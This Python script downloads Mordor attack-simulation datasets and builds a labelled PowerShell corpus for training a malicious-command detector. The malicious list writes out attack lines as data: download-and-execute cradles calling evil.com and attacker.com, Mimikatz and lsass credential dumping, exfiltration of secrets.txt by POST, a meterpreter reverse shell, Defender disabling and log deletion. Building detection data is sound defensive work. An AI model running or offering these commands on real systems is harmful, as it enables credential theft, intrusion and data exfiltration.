"""
Download real security datasets for transfer learning
- Mordor: APT simulation datasets with MITRE ATT&CK mapping
- PowerShell malware corpus: Malicious command-line examples
- EVTX samples: Windows Event Log samples
"""
import requests
import json
import os
import zipfile
import tarfile
from pathlib import Path
from tqdm import tqdm
import pandas as pd
import subprocess

class DatasetDownloader:
    def __init__(self, base_dir='data/real_datasets'):
        self.base_dir = Path(base_dir)
        self.base_dir.mkdir(parents=True, exist_ok=True)

        self.mordor_dir = self.base_dir / 'mordor'
        self.powershell_dir = self.base_dir / 'powershell_malware'
        self.evtx_dir = self.base_dir / 'evtx_samples'

        for dir_path in [self.mordor_dir, self.powershell_dir, self.evtx_dir]:
            dir_path.mkdir(parents=True, exist_ok=True)

    def download_mordor_datasets(self):
        """Download Mordor datasets from GitHub"""
        print("\n" + "="*80)
        print("DOWNLOADING MORDOR DATASETS")
        print("="*80)

        # Mordor dataset metadata URL
        mordor_api = "https://api.github.com/repos/OTRF/Security-Datasets/git/trees/master?recursive=1"

        print(f"Fetching Mordor dataset list from GitHub...")
        response = requests.get(mordor_api)

        if response.status_code != 200:
            print(f"❌ Failed to fetch Mordor datasets: {response.status_code}")
            return

        tree = response.json()['tree']

        # Filter for interesting datasets (APT scenarios with Windows process events)
        priority_datasets = [
            'apt29',
            'empire',
            'covenant',
            'carbanak',
            'powershell',
            'credential_dumping',
            'lateral_movement'
        ]

        # Find JSON files from priority datasets
        dataset_files = []
        for item in tree:
            path = item['path'].lower()
            if path.endswith('.json') or path.endswith('.zip'):
                # Check if any priority keyword is in the path
                if any(keyword in path for keyword in priority_datasets):
                    if 'metadata' not in path:  # Skip metadata files
                        dataset_files.append(item)

        print(f"Found {len(dataset_files)} relevant datasets")

        # Download first 20 datasets to avoid overwhelming storage
        max_downloads = 20
        downloaded = 0

        for file_info in dataset_files[:max_downloads]:
            if downloaded >= max_downloads:
                break

            file_path = file_info['path']
            file_name = Path(file_path).name

            # Construct raw GitHub URL
            raw_url = f"https://raw.githubusercontent.com/OTRF/Security-Datasets/master/{file_path}"

            local_path = self.mordor_dir / file_name

            if local_path.exists():
                print(f"⏭️  Skipping {file_name} (already exists)")
                continue

            try:
                print(f"📥 Downloading {file_name}...")
                response = requests.get(raw_url, stream=True)

                if response.status_code == 200:
                    total_size = int(response.headers.get('content-length', 0))

                    with open(local_path, 'wb') as f:
                        if total_size > 0:
                            for chunk in tqdm(response.iter_content(chunk_size=8192),
                                            total=total_size//8192,
                                            unit='KB'):
                                f.write(chunk)
                        else:
                            f.write(response.content)

                    downloaded += 1
                    print(f"✅ Downloaded {file_name}")
                else:
                    print(f"❌ Failed to download {file_name}: {response.status_code}")

            except Exception as e:
                print(f"❌ Error downloading {file_name}: {e}")

        print(f"\n✅ Downloaded {downloaded} Mordor datasets to {self.mordor_dir}")

    def download_powershell_malware_corpus(self):
        """Build PowerShell malware corpus from public sources"""
        print("\n" + "="*80)
        print("BUILDING POWERSHELL MALWARE CORPUS")
        print("="*80)

        # Malicious PowerShell command examples (from documented attack patterns)
        malicious_commands = [
            # Credential Dumping
            "powershell.exe -exec bypass -w hidden -nop -c IEX (New-Object Net.WebClient).DownloadString('http://evil.com/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds",
            "powershell.exe -encodedcommand JABhAD0AKABHAGUAdAAtAFcAbQBpAE8AYgBqAGUAYwB0AA==",
            "powershell.exe Invoke-Mimikatz -Command '\"privilege::debug\" \"sekurlsa::logonpasswords\"'",
            "procdump.exe -accepteula -ma lsass.exe lsass.dmp",
            "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump",

            # Command and Control
            "powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://192.168.1.100:8080/evil'))\"",
            "powershell.exe IEX (New-Object Net.WebClient).DownloadString('https://attacker.com/beacon.ps1')",
            "powershell.exe -exec bypass -c \"(New-Object System.Net.WebClient).DownloadFile('http://evil.com/payload.exe','C:\\temp\\payload.exe')\"",

            # Obfuscation
            "powershell.exe -w hidden -nop -encodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "powershell.exe -c \"${e`Nv:cO`mSPEC}[4,26,25]-join''\"",
            "powershell.exe -c \"([char[]]'noisserpxe-ekovnI')|%{$a=$_+$a};IEX $a\"",

            # Lateral Movement
            "wmic /node:target.domain.com /user:admin process call create \"powershell.exe -enc ...\""  ,
            "powershell.exe Invoke-WMIMethod -Class Win32_Process -Name Create -ArgumentList \"cmd.exe /c evil.exe\"",
            "powershell.exe Enter-PSSession -ComputerName target -Credential $cred",

            # Persistence
            "powershell.exe New-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name Update -Value C:\\temp\\evil.exe",
            "schtasks /create /tn \"WindowsUpdate\" /tr \"powershell.exe -w hidden -enc ...\" /sc onlogon",

            # Discovery
            "powershell.exe Get-ADUser -Filter * -Properties *",
            "powershell.exe Get-NetUser; Get-NetGroup; Get-NetComputer",
            "nltest /domain_trusts /all_trusts",

            # Execution
            "powershell.exe -ExecutionPolicy Bypass -File C:\\temp\\evil.ps1",
            "mshta http://evil.com/payload.hta",
            "regsvr32 /s /n /u /i:http://evil.com/file.sct scrobj.dll",
            "certutil -urlcache -split -f http://evil.com/payload.exe C:\\temp\\payload.exe",
            "bitsadmin /transfer job /download /priority high http://evil.com/malware.exe C:\\temp\\malware.exe",

            # Defense Evasion
            "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true",
            "powershell.exe Add-MpPreference -ExclusionPath C:\\temp",
            "powershell.exe Remove-Item -Path C:\\Windows\\System32\\winevt\\Logs\\Security.evtx",

            # More obfuscation variants
            "powershell.exe -w 1 -NoP -sta -NonI -Exec ByPass",
            "powershell.exe -windowstyle hidden -executionpolicy bypass -noprofile",
            "cmd.exe /c powershell.exe -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0A",
            "powershell.exe iex(iwr('http://evil.com/shell.ps1') -UseBasicParsing)",
            "powershell.exe . ( $ShellId[1]+$ShellId[13]+'x')",

            # Process Injection
            "powershell.exe Invoke-ReflectivePEInjection -PEPath evil.dll",
            "powershell.exe Invoke-Shellcode -Payload windows/meterpreter/reverse_https",

            # Collection
            "powershell.exe Get-ChildItem -Path C:\\ -Include *.doc,*.xls,*.pdf -Recurse",
            "powershell.exe Get-Clipboard | Out-File C:\\temp\\clipboard.txt",

            # Exfiltration
            "powershell.exe Invoke-WebRequest -Uri http://attacker.com/exfil -Method POST -Body (Get-Content secrets.txt)",
            "powershell.exe Compress-Archive -Path C:\\sensitive\\ -DestinationPath C:\\temp\\data.zip"
        ]

        # Benign PowerShell commands for contrast
        benign_commands = [
            "powershell.exe Get-Process",
            "powershell.exe Get-Service",
            "powershell.exe Get-ChildItem C:\\Users",
            "powershell.exe Get-EventLog -LogName System -Newest 10",
            "powershell.exe Get-Date",
            "powershell.exe Test-Connection google.com",
            "powershell.exe Get-Content file.txt",
            "powershell.exe Set-Location C:\\Users",
            "powershell.exe Get-Help Get-Process",
            "powershell.exe Write-Host 'Hello World'",
            "powershell.exe Get-NetIPAddress",
            "powershell.exe Get-Disk",
            "powershell.exe Get-Volume",
            "powershell.exe Update-Help",
            "powershell.exe Get-Command",
            "powershell.exe Select-String -Path log.txt -Pattern error",
            "powershell.exe ConvertTo-Json",
            "powershell.exe Export-Csv data.csv",
            "powershell.exe Get-WindowsFeature",
            "powershell.exe Get-Package"
        ]

        # Create corpus DataFrame
        corpus = []

        for cmd in malicious_commands:
            corpus.append({
                'command': cmd,
                'is_malicious': 1,
                'source': 'curated_malware_corpus'
            })

        for cmd in benign_commands:
            corpus.append({
                'command': cmd,
                'is_malicious': 0,
                'source': 'curated_benign_corpus'
            })

        df = pd.DataFrame(corpus)

        # Save corpus
        corpus_path = self.powershell_dir / 'powershell_corpus.csv'
        df.to_csv(corpus_path, index=False)

        print(f"✅ Created PowerShell corpus with {len(malicious_commands)} malicious and {len(benign_commands)} benign commands")
        print(f"✅ Saved to {corpus_path}")

        return df

    def download_all(self):
        """Download all datasets"""
        print("Starting dataset download process...")

        # Download datasets
        self.download_mordor_datasets()
        self.download_powershell_malware_corpus()

        print("\n" + "="*80)
        print("DOWNLOAD COMPLETE")
        print("="*80)
        print(f"\nDatasets saved to: {self.base_dir}")
        print(f"  - Mordor: {self.mordor_dir}")
        print(f"  - PowerShell: {self.powershell_dir}")
        print(f"  - EVTX: {self.evtx_dir}")

        # Print summary
        mordor_files = list(self.mordor_dir.glob('*'))
        powershell_files = list(self.powershell_dir.glob('*'))

        print(f"\nDataset Summary:")
        print(f"  - Mordor files: {len(mordor_files)}")
        print(f"  - PowerShell corpus files: {len(powershell_files)}")

def main():
    downloader = DatasetDownloader()
    downloader.download_all()

if __name__ == "__main__":
    main()
